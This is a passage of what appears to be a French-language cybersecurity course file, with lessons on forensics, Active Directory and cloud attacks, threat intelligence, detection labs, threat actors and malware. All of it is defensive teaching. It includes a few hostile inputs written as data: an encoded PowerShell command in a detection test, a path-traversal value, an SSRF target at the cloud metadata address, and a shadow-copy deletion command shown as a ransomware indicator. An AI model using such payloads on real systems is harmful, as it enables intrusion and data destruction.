      "Cette leçon couvre les preuves volatiles et les images mémoire, l'imagerie forensique et les bloqueurs d'écriture, les obligations de conservation légale, les chronologies et les artefacts Windows clés, le confinement versus l'éradication, la communication hors bande, les playbooks, la notification et les leçons apprises.",
    ],
    learn: [
      {
        heading: 'Préserver les preuves',
        body: [
          "Prenez une image mémoire avant d'éteindre un système : la RAM contient les processus en cours, les connexions réseau, les clés de chiffrement et les logiciels malveillants sans fichier qui disparaissent à l'extinction. Capturez-la avec des outils comme WinPmem (Windows) ou LiME (Linux) et analysez-la avec Volatility.",
          "Une image forensique est une copie bit à bit de tout le disque, y compris les fichiers supprimés et l'espace non alloué, contrairement à une copie de fichiers ordinaire. Calculez l'empreinte de la source et de l'image avant et après l'acquisition pour prouver l'intégrité, et utilisez un bloqueur d'écriture pour empêcher toute modification du support de preuve.",
          "Une obligation de conservation légale (legal hold) ordonne à l'organisation de préserver les données pertinentes de la suppression, en passant outre les calendriers de conservation normaux.",
        ],
      },
      {
        heading: 'Analyse',
        body: [
          "L'analyse chronologique ordonne les artefacts par date pour reconstruire ce que l'attaquant a fait ; des outils comme Plaso construisent des « super-chronologies » à partir de dizaines de sources à la fois.",
          "Sous Windows, les fichiers Prefetch, avec Amcache et ShimCache, montrent quels programmes se sont exécutés et quand, même après que l'attaquant a supprimé l'exécutable.",
        ],
      },
      {
        heading: 'Mener la réponse',
        body: [
          "Le confinement arrête la propagation (isoler les hôtes, désactiver les comptes, bloquer le C2) ; l'éradication retire la cause (logiciel malveillant, persistance, vulnérabilité exploitée). Puis récupérez, et surveillez de près toute réinfection.",
          "Pendant un incident majeur, communiquez hors bande : l'attaquant lit peut-être les e-mails et les discussions habituels. Utilisez un canal séparé convenu à l'avance. Un playbook est une procédure prédéfinie, étape par étape, pour un type d'incident, comme l'hameçonnage, un rançongiciel ou un compte compromis, pour que personne n'improvise sous pression.",
          "La direction décide, avec un conseil juridique, s'il faut notifier les régulateurs et les clients, et quand, selon les lois et contrats applicables. Les délais varient : le RGPD exige 72 heures pour le régulateur, et les entreprises américaines cotées doivent divulguer les incidents importants à la SEC dans les quatre jours ouvrés suivant la détermination de leur importance.",
          "Terminez par une revue des leçons apprises sans blâme, puis mettez à jour les playbooks et les détections.",
        ],
      },
    ],
    examples: [
      {
        title: 'Ordre de volatilité en pratique',
        code: "1. Registres CPU, cache          (disparus en nanosecondes - rarement capturés)\n2. Mémoire, connexions réseau    (winpmem / netstat -ano)\n3. Processus en cours            (arbre de processus EDR)\n4. Disque                        (image forensique via bloqueur d'écriture)\n5. Journaux distants             (SIEM, pare-feu)\n6. Sauvegardes et archives",
        explanation: "Collectez d'abord les preuves les plus volatiles. Débrancher avant de capturer la mémoire détruit le logiciel malveillant en cours d'exécution, les clés et l'état du réseau.",
      },
    ],
    cheatSheet: [
      ["Image mémoire d'abord", 'RAM : processus, connexions, clés, logiciel malveillant sans fichier'],
      ['WinPmem / LiME / Volatility', 'Capturer la RAM Windows / Linux / analyser'],
      ['Image forensique', "Bit à bit, espace supprimé inclus ; en calculer l'empreinte"],
      ["Bloqueur d'écriture", 'Aucune modification du support de preuve'],
      ['Conservation légale', 'Préserver les données ; passe outre la conservation'],
      ['Chronologie (Plaso)', 'Reconstruire les actions par date'],
      ['Prefetch / Amcache / ShimCache', "Ce qui s'est exécuté sous Windows, et quand"],
      ['Confinement vs éradication', 'Arrêter la propagation vs retirer la cause'],
      ['Communication hors bande', "L'attaquant peut lire e-mails et discussions"],
      ['Notification', 'Direction + juridique ; RGPD 72 h, SEC 4 jours ouvrés'],
      ['Leçons apprises', 'Sans blâme ; mettre à jour playbooks et détections'],
    ],
    further_reading: [
      { title: 'NIST SP 800-61 Rev. 2 : Guide de traitement des incidents de sécurité informatique', url: 'https://csrc.nist.gov/pubs/sp/800/61/r2/final' },
      { title: "NIST SP 800-86 : Guide d'intégration des techniques forensiques à la réponse aux incidents", url: 'https://csrc.nist.gov/pubs/sp/800/86/final' },
      { title: 'Volatility Foundation — analyse forensique de la mémoire', url: 'https://www.volatilityfoundation.org/' },
    ],
  },

  'cy-ad-cloud-attacks': {
    overview: [
      "Active Directory et les fournisseurs d'identité cloud sont les endroits où un seul compte compromis peut devenir le contrôle de tout. Les attaquants ont rarement besoin d'exploits exotiques : ils suivent les chemins de permissions et volent des jetons.",
      "Cette leçon couvre les chemins d'attaque BloodHound, les Golden Tickets et DCSync, LAPS et le modèle d'administration en niveaux, la fatigue MFA et l'hameçonnage adversary-in-the-middle, et les attaques d'identité cloud, des clés divulguées au vol de jeton.",
    ],
    learn: [
      {
        heading: "Chemins d'attaque Active Directory",
        body: [
          "BloodHound cartographie les relations Active Directory (appartenances aux groupes, sessions, ACL) pour montrer les chemins d'attaque de n'importe quel compte vers les comptes privilégiés. Les défenseurs l'utilisent aussi, pour trouver et supprimer d'abord les chemins les plus risqués.",
          "Un Golden Ticket est un ticket d'octroi de tickets Kerberos forgé avec l'empreinte du compte KRBTGT, qui donne un accès à tout le domaine. Remédiez en réinitialisant le mot de passe KRBTGT deux fois, car le mot de passe précédent reste valide. DCSync usurpe un contrôleur de domaine pour demander des empreintes de mots de passe via la réplication ; il faut des droits de réplication, surveillez donc l'Event ID 4662 pour les GUID de réplication provenant de comptes non-DC.",
        ],
      },
      {
        heading: 'Durcir AD',
        body: [
          "Des mots de passe d'administrateur local partagés permettent à une machine compromise de toutes les déverrouiller. Windows LAPS donne à chaque appareil un mot de passe d'administrateur local unique et rotatif.",
          "Le modèle d'administration en niveaux sépare les comptes d'administration des contrôleurs de domaine, des serveurs et des postes de travail, de sorte que des identifiants volés sur un ordinateur portable ne peuvent jamais exposer un administrateur de domaine.",
        ],
      },
      {
        heading: 'Déjouer le MFA',
        body: [
          "La fatigue MFA (push bombing) inonde de demandes push jusqu'à ce qu'un utilisateur fatigué en approuve une ; la correspondance de nombre et le MFA résistant à l'hameçonnage l'arrêtent. Les kits d'hameçonnage adversary-in-the-middle comme Evilginx servent de proxy à la vraie page de connexion et volent le cookie de session après que l'utilisateur a terminé le MFA. FIDO2 et les clés d'accès (passkeys) y résistent parce que l'identifiant est lié au domaine authentique.",
        ],
      },
      {
        heading: "Attaques d'identité cloud",
        body: [
          "L'accès initial cloud courant vient de clés d'accès divulguées (souvent dans des dépôts de code) et d'un stockage public mal configuré : analysez les dépôts à la recherche de secrets et bloquez les buckets publics par défaut. Un octroi de consentement OAuth illicite trompe un utilisateur pour lui faire approuver l'accès d'une application malveillante à ses données ; restreignez le consentement utilisateur et relisez régulièrement les permissions des applications.",
          "Le plan de contrôle cloud (la couche IAM et API) est critique, car qui le contrôle contrôle chaque ressource. Protégez les comptes root et administrateur global par un MFA fort, des alertes et des procédures break-glass. Le vol de jeton dérobe des jetons de session ou d'actualisation pour agir en tant qu'utilisateur sans le mot de passe ni le MFA ; des durées de vie de jeton courtes, la liaison de jeton et l'accès conditionnel le limitent.",
        ],
      },
    ],
    examples: [
      {
        title: 'Repérer le Kerberoasting',
        code: "Événement 4769 (ticket de service Kerberos demandé)\n  Compte :        jdoe\n  Service :       MSSQLSvc/sql01.corp.local:1433\n  Chiffr. ticket : 0x17 (RC4-HMAC)\n  ...répété pour 46 comptes de service différents en 2 minutes",
        explanation: "Un utilisateur qui demande des tickets RC4 pour des dizaines de SPN est un motif classique de Kerberoasting : les tickets sont cassés hors ligne. Défendez-vous avec de longs mots de passe gMSA et un chiffrement AES uniquement.",
      },
    ],
    cheatSheet: [
      ['BloodHound', "Graphe des chemins d'attaque AD (attaque et défense)"],
      ['Golden Ticket', "TGT forgé depuis l'empreinte KRBTGT ; réinitialiser KRBTGT deux fois"],
      ['DCSync', 'Réplication pour voler les empreintes ; surveiller 4662'],
      ['Windows LAPS', "Mots de passe d'administrateur local uniques et rotatifs"],
      ['Administration en niveaux', 'Administrateurs DC / serveur / poste séparés'],
      ['Fatigue MFA', 'Push bombing ; correspondance de nombre'],
      ['AiTM (Evilginx)', 'Vole le cookie de session ; FIDO2 résiste'],
      ['Clés divulguées / buckets publics', "Premier accès initial cloud"],
      ['Octroi de consentement illicite', 'Application OAuth malveillante ; restreindre le consentement'],
      ['Plan de contrôle', 'La couche IAM/API contrôle tout'],
      ['Vol de jeton', 'Durées courtes, liaison, accès conditionnel'],
    ],
    further_reading: [
      { title: 'Documentation BloodHound', url: 'https://bloodhound.readthedocs.io/' },
      { title: 'HackTricks — Méthodologie Active Directory', url: 'https://book.hacktricks.xyz/windows-hardening/active-directory-methodology' },
      { title: "Vue d'ensemble de l'accès conditionnel Microsoft Entra", url: 'https://learn.microsoft.com/en-us/entra/identity/conditional-access/overview' },
    ],
  },
  "cy-threat-intel": {
    "cheatSheet": [
      [
        "Stratégique / opérationnel / tactique",
        "Dirigeants / campagnes / TTP et IoC"
      ],
      [
        "Cycle de vie",
        "Orientation, collecte, traitement, analyse, diffusion, retour"
      ],
      [
        "CISA KEV",
        "Exploitées connues : corriger d'abord"
      ],
      [
        "EPSS",
        "Probabilité d'exploitation prochaine"
      ],
      [
        "Attribution",
        "Qui : difficile, moins actionnable que les TTP"
      ],
      [
        "TLP",
        "RED, AMBER, GREEN, CLEAR"
      ],
      [
        "Hypothèse",
        "Énoncé testable sur le comportement attaquant"
      ],
      [
        "Stack counting",
        "Valeurs rares dans le parc"
      ],
      [
        "Produit de la chasse",
        "Une détection nouvelle ou meilleure"
      ],
      [
        "Honeytokens",
        "Identifiants leurres : alertes haute fidélité"
      ]
    ],
    "examples": [
      {
        "code": "Pyramide de la douleur\nValeurs de hachage  d41d8cd9...        trivial à changer pour l'attaquant\nAdresses IP         185.220.101.4      facile\nNoms de domaine     upd-check[.]net    simple\nArtefacts           clé Run 'Updater'  agaçant\nOutils              Cobalt Strike      difficile\nTTP                 T1003.001 LSASS    dur - force une nouvelle méthode",
        "explanation": "Bloquer un hachage coûte à l'attaquant une recompilation ; détecter l'accès à la mémoire LSASS lui coûte sa méthode. Priorisez le renseignement que vous pouvez transformer en détections comportementales.",
        "title": "De l'IOC au TTP"
      }
    ],
    "further_reading": [
      {
        "title": "CISA Known Exploited Vulnerabilities Catalog",
        "url": "https://www.cisa.gov/known-exploited-vulnerabilities-catalog"
      },
      {
        "title": "FIRST — Exploit Prediction Scoring System (EPSS)",
        "url": "https://www.first.org/epss/"
      },
      {
        "title": "FIRST — Traffic Light Protocol",
        "url": "https://www.first.org/tlp/"
      }
    ],
    "learn": [
      {
        "body": [
          "Le renseignement sur les menaces existe à trois niveaux, de la salle du conseil à la console du SOC.",
          {
            "stack": {
              "items": [
                {
                  "badge": "S",
                  "does": "Tendances et risques à long terme pour les décideurs.",
                  "name": "Stratégique",
                  "tag": "Dirigeants"
                },
                {
                  "badge": "O",
                  "does": "Campagnes précises entre les deux : qui, quoi et quand.",
                  "name": "Opérationnel",
                  "tag": "Planificateurs"
                },
                {
                  "badge": "T",
                  "does": "TTP et IoC à détecter et bloquer.",
                  "name": "Tactique",
                  "tag": "Défenseurs"
                }
              ],
              "title": "Niveaux de renseignement"
            }
          },
          "Le cycle de vie du renseignement part des questions auxquelles votre organisation doit répondre, pas des flux que vous pouvez acheter.",
          {
            "stack": {
              "items": [
                {
                  "badge": "1",
                  "does": "Fixer les besoins : quelles décisions ce renseignement doit-il soutenir ?",
                  "name": "Orientation"
                },
                {
                  "badge": "2",
                  "does": "Recueillir les données des flux, journaux, OSINT et partenaires.",
                  "name": "Collecte"
                },
                {
                  "badge": "3",
                  "does": "Normaliser, traduire et dédupliquer les données brutes.",
                  "name": "Traitement"
                },
                {
                  "badge": "4",
                  "does": "Transformer les données en jugements qui répondent aux besoins.",
                  "name": "Analyse"
                },
                {
                  "badge": "5",
                  "does": "Le livrer au bon public sous une forme utilisable.",
                  "name": "Diffusion"
                },
                {
                  "badge": "6",
                  "does": "Demander aux consommateurs ce qui a aidé, et affiner le cycle suivant.",
                  "name": "Retour"
                }
              ],
              "title": "Le cycle de vie du renseignement"
            }
          }
        ],
        "heading": "Niveaux et cycle de vie du renseignement"
      },
      {
        "body": [
          "Le catalogue Known Exploited Vulnerabilities (KEV) de la CISA liste les vulnérabilités confirmées comme exploitées dans la nature ; corrigez celles-là d'abord (les agences fédérales américaines ont des délais obligatoires). EPSS, de FIRST, estime la probabilité qu'une vulnérabilité soit exploitée bientôt. Combinez KEV, EPSS, CVSS et le contexte de vos actifs plutôt que de trier par CVSS seul.",
          "L'attribution — identifier qui est derrière une attaque — est difficile et souvent moins utile à un défenseur que de connaître les TTP, qui sont ce que vous pouvez réellement détecter."
        ],
        "heading": "Prioriser quoi corriger"
      },
      {
        "body": [
          "Le Traffic Light Protocol étiquette l'ampleur de partage autorisée du renseignement : TLP:RED (destinataires nommés uniquement), AMBER, GREEN et TLP:CLEAR (public).",
          "Une chasse part d'une hypothèse testable sur le comportement de l'attaquant dans votre environnement, par exemple « les attaquants utilisent les tâches planifiées pour la persistance sur les serveurs ». Le stack counting compte les occurrences d'une valeur dans le parc pour faire ressortir les valeurs rares : un autorun sur 3 hôtes sur 5 000 se voit immédiatement.",
          "Une chasse réussie devrait produire une détection automatisée nouvelle ou améliorée. Les chasses qui ne trouvent rien documentent quand même la couverture."
        ],
        "heading": "Partage et chasse"
      },
      {
        "body": [
          "L'avantage clé de la technologie de déception (deception), ce sont des alertes à très haute fidélité, parce que les utilisateurs légitimes ne touchent jamais aux leurres. Les honeytokens, comme de faux identifiants plantés en mémoire ou dans des fichiers, attrapent les attaquants pendant le déplacement latéral."
        ],
        "heading": "Déception"
      },
      {
        "body": [
          "Partez d'un rapport réel : le renseignement dit qu'un affilié ransomware exploite des appliances VPN exposées sur Internet, et liste les adresses IP et user-agents de ses scans. Le rapport seul ne change rien — c'est la chasse qui le transforme en défense.",
          "Formulez une hypothèse testable : « Si l'affilié nous a sondés, les journaux de notre passerelle VPN montreront des tentatives d'authentification depuis ces adresses sur les 30 derniers jours. » Cherchez dans les journaux et vérifiez si une tentative a réussi — un sondage est du bruit, une connexion réussie est un incident.",
          "Quoi que vous trouviez, fermez la boucle. Un résultat positif devient confinement, adresse bloquée et nouvelle détection du motif de scan. Aucun résultat produit quand même quelque chose : une détection qui surveille désormais le motif, et une note que la couverture existe. C'est la différence entre collecter du renseignement et l'utiliser."
        ],
        "heading": "Une chasse travaillée : du renseignement à la détection"
      }
    ],
    "overview": [
      "Le renseignement sur les menaces n'est utile que s'il change ce que font les défenseurs : quelle vulnérabilité corriger d'abord, quel comportement traquer, quelle détection écrire. La chasse (hunting) ferme la boucle en testant le renseignement contre votre propre environnement.",
      "Cette leçon couvre les niveaux de renseignement et son cycle de vie, la priorisation des vulnérabilités avec KEV et EPSS, l'attribution, les règles de partage (TLP), les hypothèses et techniques de chasse, et la déception (deception)."
    ]
  },
  "cy-detection-labs": {
    "cheatSheet": [
      [
        "T1110 credential stuffing",
        "Rafale de 401, nombreux utilisateurs, une source"
      ],
      [
        "T1595 énumération",
        "Pic de 404, nombreux chemins distincts"
      ],
      [
        "T1552.005 SSRF",
        "url= vers 169.254.169.254"
      ],
      [
        "T1083 traversal",
        "Décoder d'abord ; surveiller %252e double encodage"
      ],
      [
        "Volumétrique contre slowloris",
        "RPS élevé contre concurrence qui ne finit jamais"
      ],
      [
        "connflood",
        "Connexions ≈ requêtes"
      ],
      [
        "Rapid reset",
        "CVE-2023-44487 : ouverts ≫ terminés"
      ],
      [
        "NTP monlist",
        "~556x, port source UDP 123"
      ],
      [
        "Réflexion memcached",
        "10 000x+, UDP 11211"
      ],
      [
        "T1036 déguisement",
        "Extension double ou incohérente"
      ],
      [
        "T1547.001 / T1053.005",
        "Clé Run (Sysmon 12/13) / tâche (4698)"
      ],
      [
        "T1071 beacon",
        "Périodicité, pas volume"
      ],
      [
        "events.jsonl",
        "Vérité terrain pour noter les détections"
      ]
    ],
    "examples": [
      {
        "code": "rule: encoded_powershell\ntest:\n  given:  process.command_line = \"powershell.exe -nop -enc SQBFAFgA\"\n  expect: alert\n  given:  process.command_line = \"powershell.exe -File backup.ps1\"\n  expect: no_alert",
        "explanation": "Chaque règle est livrée avec un échantillon malveillant et un échantillon bénin : un changement qui casse la détection ou inonde les analystes de faux positifs échoue en CI, pas en production.",
        "title": "Un test de détection en code"
      }
    ],
    "further_reading": [
      {
        "title": "DetectionLab — Chris Long",
        "url": "https://github.com/clong/DetectionLab"
      },
      {
        "title": "Atomic Red Team",
        "url": "https://github.com/redcanaryco/atomic-red-team"
      },
      {
        "title": "Splunk Attack Range",
        "url": "https://github.com/splunk/attack_range"
      }
    ],
    "learn": [
      {
        "body": [
          "Le credential stuffing (T1110) se voit comme une rafale de réponses 401 pour de nombreux noms d'utilisateur distincts depuis une source contre `/login`. L'énumération et le directory busting (T1595) se voient comme un pic de 404 sur de nombreux chemins distincts depuis une source, avec quelques 200 révélant du vrai contenu ; les accès à `/.git`, `/.env` ou aux chemins d'administration méritent l'attention.",
          "L'exercice SSRF vise un paramètre `url=` vers `169.254.169.254`, le point de terminaison des métadonnées d'instance cloud, où la SSRF peut divulguer des identifiants IAM (T1552.005). Un niveau web ne devrait jamais récupérer des URL arbitraires fournies par l'utilisateur. Pour le path traversal (T1083), une valeur `file=` comme `..%2f..%2fetc/passwd` enseigne la règle de correspondance : décodez une fois avant de comparer, et surveillez le double encodage (`%252e`) qu'un seul décodage laisse en `%2e`."
        ],
        "heading": "Traces d'attaques web"
      },
      {
        "body": [
          "Chez la victime, un flood volumétrique montre beaucoup de requêtes par seconde sur des connexions réutilisées ; slowloris montre la concurrence qui grimpe pendant que les requêtes ne se terminent jamais. Un flood de connexions ouvre un socket neuf par requête (connexions ≈ requêtes), tandis qu'un flood volumétrique réutilise les connexions keep-alive (requêtes très supérieures aux connexions).",
          "Le vecteur rapid-reset modélise CVE-2023-44487 : les flux initiés dépassent largement les flux terminés, et les connexions s'ouvrent puis avortent ou se réinitialisent presque immédiatement.",
          "Le lab d'amplification mesure le facteur d'amplification de chaque protocole sans attaquer personne, parce qu'il ne falsifie jamais une IP source : les grosses réponses reviennent à l'expéditeur. NTP `monlist` amplifie environ 556x, en répondant depuis le port source UDP 123 ; memcached sur UDP 11211 est bien plus haut (la CISA liste 10 000x à 51 000x), ce qui explique pourquoi des serveurs memcached exposés étaient derrière des floods records."
        ],
        "heading": "DDoS et amplification"
      },
      {
        "body": [
          "Le leurre se déguise (T1036) avec une extension double ou incohérente : le nom prétend `.pdf` ou `.txt`, mais le vrai type est exécutable. Corréléz la Mark of the Web (Zone.Identifier) du fichier téléchargé avec son exécution ultérieure.",
          "L'étape de persistance écrit une clé Run, attrapée par les Event ID Sysmon 12 et 13 (clé et valeur de registre définies) sur `...\\CurrentVersion\\Run` ou par un diff Autoruns (T1547.001), et simule une tâche planifiée, attrapée par l'Event ID Security 4698 ou `schtasks.exe` dans la télémétrie de processus (T1053.005). Son beacon C2 (T1071) se trouve par la périodicité, pas le volume : de petits check-ins répétés vers une destination à intervalle presque constant."
        ],
        "heading": "La chaîne du leurre carte-cadeau"
      },
      {
        "body": [
          "Chaque lab écrit un fichier `events.jsonl` : une chronologie de vérité terrain de ce que la simulation a exactement fait. Lancez un exercice, capturez-le avec Sysmon, un EDR ou Wireshark, puis comparez vos alertes au corrigé. Tout ce qui est dans le corrigé et que vous n'avez pas attrapé est votre prochaine détection à écrire."
        ],
        "heading": "Notez-vous avec le corrigé"
      }
    ],
    "overview": [
      "Lire sur les détections ne mène que jusqu'à un certain point. Les simulations CyberSecurity_Lab génèrent de vraies traces d'attaque en sécurité : vous pouvez lancer un exercice, le capturer avec vos propres outils et vérifier ce que vous avez réellement attrapé.",
      "Cette leçon parcourt les quatre labs (attaques web, DDoS, amplification et la chaîne du leurre carte-cadeau), l'apparence de chaque attaque dans la télémétrie, et comment utiliser le corrigé de chaque lab pour noter vos détections."
    ]
  },
  "cy-threat-actors": {
    "cheatSheet": [
      [
        "APT",
        "Dotée de ressources, patiente, ciblée (souvent État-nation)"
      ],
      [
        "Hacktiviste",
        "Cause politique, veut de la publicité"
      ],
      [
        "Types d'initiés",
        "Malveillant, négligent, compromis"
      ],
      [
        "TTP",
        "Tactiques, techniques, procédures"
      ],
      [
        "Whaling",
        "Spear phishing visant les dirigeants"
      ],
      [
        "Vishing / smishing",
        "Phishing vocal / par SMS"
      ],
      [
        "BEC",
        "Fraude e-mail de dirigeant, en général sans malware"
      ],
      [
        "Prétexte",
        "Scénario inventé pour extraire de l'info"
      ],
      [
        "Appâtage",
        "Leurre tentant : clé USB, faux téléchargement"
      ],
      [
        "Tailgating",
        "Suivre quelqu'un à travers une porte sécurisée"
      ],
      [
        "Watering hole",
        "Compromettre les sites que la cible visite"
      ],
      [
        "Typosquatting",
        "Domaines sosies pour le phishing"
      ]
    ],
    "examples": [
      {
        "code": "Type d'acteur      Motif           Cible typique         Pertinence pour un hôpital régional\n-----------------  --------------  --------------------  -----------------------------------\nÉquipe ransomware  Argent          Quiconque paiera     Élevée\nÉtat-nation        Espionnage      Recherche, gouv.      Moyenne (données d'essais cliniques)\nHacktiviste        Idéologie       Sites publics         Faible-moyenne\nInitié             Argent/grief    Son employeur         Moyenne",
        "explanation": "La modélisation des menaces commence par qui risque de venir pour vous et pourquoi ; c'est cela, pas les gros titres, qui décide où va le budget.",
        "title": "Profiler un acteur pour votre organisation"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — Groups",
        "url": "https://attack.mitre.org/groups/"
      },
      {
        "title": "The DFIR Report",
        "url": "https://thedfirreport.com/"
      },
      {
        "title": "CISA — Acteurs cyber d'État-nation",
        "url": "https://www.cisa.gov/topics/cyber-threats-and-advisories/nation-state-cyber-actors"
      }
    ],
    "learn": [
      {
        "body": [
          "Les menaces persistantes avancées (APT), en général soutenues par un État-nation, sont dotées de ressources, patientes et ciblées : elles séjournent des mois dans les réseaux pour l'espionnage ou le sabotage. Les attaquants opportunistes arrosent ransomware et phishing largement, en optimisant le volume plutôt qu'une victime précise.",
          "Les hacktivistes agissent pour des causes politiques ou sociales et veulent de la publicité — défigurations et DDoS sont leur signature. Le crime organisé veut de l'argent et exploite le ransomware-as-a-service comme une entreprise. Les initiés viennent en trois saveurs : malveillant, négligent (l'utilisateur qui a cliqué) et compromis (dont un extérieur pilote désormais le compte). Le shadow IT — des applications non sanctionnées détenant de vraies données — est un risque adjacent aux initiés qui vit entièrement hors de la visibilité sécurité.",
          "TTP signifie tactiques, techniques et procédures : le manuel de jeu de l'attaquant. MITRE ATT&CK catalogue les TTP pour que les défenseurs détectent des motifs comportementaux plutôt que de chasser des indicateurs individuels. Profiler quels acteurs ciblent votre secteur vous dit quelles TTP prioriser."
        ],
        "heading": "Qui attaque et pourquoi"
      },
      {
        "body": [
          "Le phishing est une tromperie de masse par e-mail ; le spear phishing cible des personnes précises ; le whaling cible les dirigeants seniors avec des prétextes profondément recherchés. Le vishing déplace l'arnaque vers les appels vocaux (« support informatique » demandant votre code MFA) et le smishing vers les SMS, souvent de fausses alertes de livraison ou de banque.",
          "La compromission d'e-mail d'entreprise (BEC) ne porte presque jamais de malware : un compte de dirigeant usurpé ou détourné ordonne un virement ou un changement de facture uniquement sur la confiance, d'où la formation propre des équipes finance. Le prétexte invente un scénario pour extraire de l'information, l'appâtage (baiting) fait miroiter quelque chose de tentant (la clé USB sur le parking), et le tailgating suit une personne autorisée à travers une porte sécurisée.",
          "Les attaques watering hole compromettent les sites que les cibles visitent déjà au lieu de les attaquer directement. Le typosquatting enregistre des domaines sosies pour récolter des identifiants. Les campagnes d'influence coordonnent la désinformation via de faux personas. Le clone phishing copie un vrai e-mail et y remplace les liens par des liens malveillants, tandis que le pharming empoisonne le DNS pour que même des URL correctement tapées atterrissent sur la copie de l'attaquant. La défense contre tout cela, c'est le processus et la culture : vérifiez hors bande."
        ],
        "heading": "Vecteurs d'ingénierie sociale"
      },
      {
        "body": [
          "Savoir qui pourrait vous attaquer n'est utile que si cela change ce que vous faites. Commencez par les acteurs réalistement intéressés par votre organisation et cherchez les techniques qu'ils sont connus pour utiliser ; les groupes MITRE ATT&CK et les rapports de menace des fournisseurs les listent. Puis vérifiez si votre journalisation verrait ces techniques et si vos contrôles les arrêteraient. Cette liste d'écarts est une bien meilleure feuille de route sécurité qu'un top dix générique.",
          "La capacité et le motif fixent aussi les attentes en réponse à incident. Une équipe ransomware motivée par l'argent veut un paiement rapide et passera de l'accès au chiffrement en quelques jours. Un groupe soutenu par un État peut rester caché des mois : trouver un implant devrait donc lancer une chasse aux autres plutôt que se terminer par la réimage d'une machine."
        ],
        "heading": "Transformer la connaissance des acteurs en défense"
      }
    ],
    "overview": [
      "Toute défense commence par savoir qui pourrait attaquer et pourquoi. Une banque fait face au crime organisé qui chasse l'argent ; un sous-traitant de défense fait face à des États-nations qui chassent des secrets ; tout le monde fait face au phishing. Les acteurs de la menace diffèrent en ressources, patience et objectifs — et ces différences dictent les contrôles qui comptent le plus.",
      "Cette leçon couvre les grands types d'acteurs (APT d'État-nation, hacktivistes, initiés, crime organisé), le concept de TTP, et les vecteurs d'ingénierie sociale que Security+ attend que vous reconnaissiez : variantes de phishing, BEC, prétexte, watering holes et plus."
    ]
  },
  "cy-malware": {
    "cheatSheet": [
      [
        "Ransomware",
        "Chiffre les données, exige un paiement"
      ],
      [
        "Double extorsion",
        "Chiffrer + menacer de divulguer"
      ],
      [
        "Troie / RAT",
        "Installateur déguisé / contrôle distant"
      ],
      [
        "Ver contre virus",
        "Se propage seul contre hôte + utilisateur"
      ],
      [
        "Sans fichier",
        "Mémoire seulement via outils légitimes"
      ],
      [
        "Rootkit / bootkit",
        "Se cache dans l'OS / dans le démarrage"
      ],
      [
        "Bombe logique",
        "Se déclenche sur condition ou date"
      ],
      [
        "Porte dérobée",
        "Accès caché contournant l'authentification"
      ],
      [
        "Packer",
        "Évite les signatures par chiffrement"
      ],
      [
        "Polymorphe",
        "Re-chiffre chaque copie"
      ],
      [
        "Process hollowing",
        "Code malveillant dans la mémoire d'un processus légitime"
      ],
      [
        "Wiper",
        "Détruit les données, pas de rançon (NotPetya)"
      ]
    ],
    "examples": [
      {
        "code": "$ sha256sum invoice.exe\n7a1c...9e3f  invoice.exe          -> chercher sur VirusTotal\n$ file invoice.exe\nPE32 executable (GUI) Intel 80386  -> binaire Windows malgré 'invoice'\n$ strings -n 8 invoice.exe | grep -Ei 'http|\\.onion|vssadmin'\nvssadmin delete shadows /all /quiet  -> comportement ransomware",
        "explanation": "Hachage, type de fichier et chaînes prennent une minute et n'exigent aucune exécution. Supprimer les copies d'ombre est un fort indicateur de ransomware. N'exécutez la suite que dans un bac à sable isolé.",
        "title": "Triage statique d'un échantillon"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — Software",
        "url": "https://attack.mitre.org/software/"
      },
      {
        "title": "MalwareBazaar — abuse.ch",
        "url": "https://bazaar.abuse.ch/"
      },
      {
        "title": "NIST SP 800-83 Rev. 1 : Guide to Malware Incident Prevention and Handling",
        "url": "https://csrc.nist.gov/pubs/sp/800/83/r1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "Le ransomware chiffre les données et exige un paiement ; les souches modernes ajoutent la double extorsion, menaçant de publier les données volées, raison pour laquelle les sauvegardes seules ne le battent plus. Un cheval de Troie se déguise en logiciel légitime que l'utilisateur installe volontiers, et un RAT (Remote Access Trojan) donne ensuite à l'attaquant le contrôle distant complet de la machine.",
          "Les vers se propagent eux-mêmes à travers les réseaux tandis que les virus ont besoin d'un fichier hôte et d'une action utilisateur pour se répandre. Le malware sans fichier tourne entièrement en mémoire via des outils légitimes comme PowerShell et WMI, sans laisser de binaire à trouver pour l'antivirus — mais l'EDR et Sysmon peuvent encore le voir. Les rootkits se cachent en subvertissant le système d'exploitation lui-même, et les bootkits vont plus loin, infectant le processus de démarrage pour survivre même à une réinstallation de l'OS ; Secure Boot est l'atténuation.",
          "Les keyloggers enregistrent les frappes pour voler des identifiants, le spyware surveille secrètement l'activité, les bombes logiques attendent une condition de déclenchement (la vengeance classique de l'admin mécontent) et les portes dérobées fournissent un accès caché contournant l'authentification normale. Les droppers et downloaders sont des malwares de première étape dont le seul travail est de livrer la vraie charge."
        ],
        "heading": "Le zoo des malwares"
      },
      {
        "body": [
          "Les attaquants cachent le malware avec des packers et crypters qui compressent ou chiffrent le binaire pour battre la détection par signature — les exécutables packés à haute entropie sont eux-mêmes un signal d'alerte. Le malware polymorphe re-chiffre chaque copie tandis que le malware métamorphe réécrit son propre code, battant tous deux la détection par hachage. Le process hollowing remplace la mémoire d'un processus légitime par du code malveillant, et l'injection DLL force des processus de confiance à charger des bibliothèques hostiles.",
          "Les botnets mettent en réseau des machines compromises pour le DDoS, le spam et le cryptojacking — le vol de calcul pour miner de la cryptomonnaie, trahi par des pics CPU inexpliqués. Les wipers détruisent les données sans option de récupération (NotPetya se faisait passer pour un ransomware mais était un wiper), et le ransomware-as-a-service laisse les criminels louer des kits d'attaque à des affiliés, abaissant la barrière de compétence pour tout le monde."
        ],
        "heading": "Évasion et analyse"
      },
      {
        "body": [
          "Aucun contrôle unique n'arrête le malware : les défenses couvrent donc chaque étape. Avant l'exécution : filtrage e-mail, blocage des macros venant d'Internet, listes d'autorisation d'applications, et correction des navigateurs et lecteurs de documents. Pendant l'exécution : un EDR qui surveille les comportements comme Office lançant PowerShell ou des renommages massifs de fichiers, et des règles de réduction de surface d'attaque. Après l'exécution : filtrage de sortie réseau pour casser le command and control, et moindre privilège pour qu'un utilisateur compromis ne puisse pas tout atteindre.",
          "La récupération fait partie de la défense. Des sauvegardes hors ligne ou immuables, testées régulièrement, transforment le ransomware d'événement existentiel en événement coûteux. Combinez cela avec un plan d'incident qui dit qui isole les hôtes et qui décide des reconstructions, et l'organisation peut répondre en heures au lieu d'improviser pendant des jours."
        ],
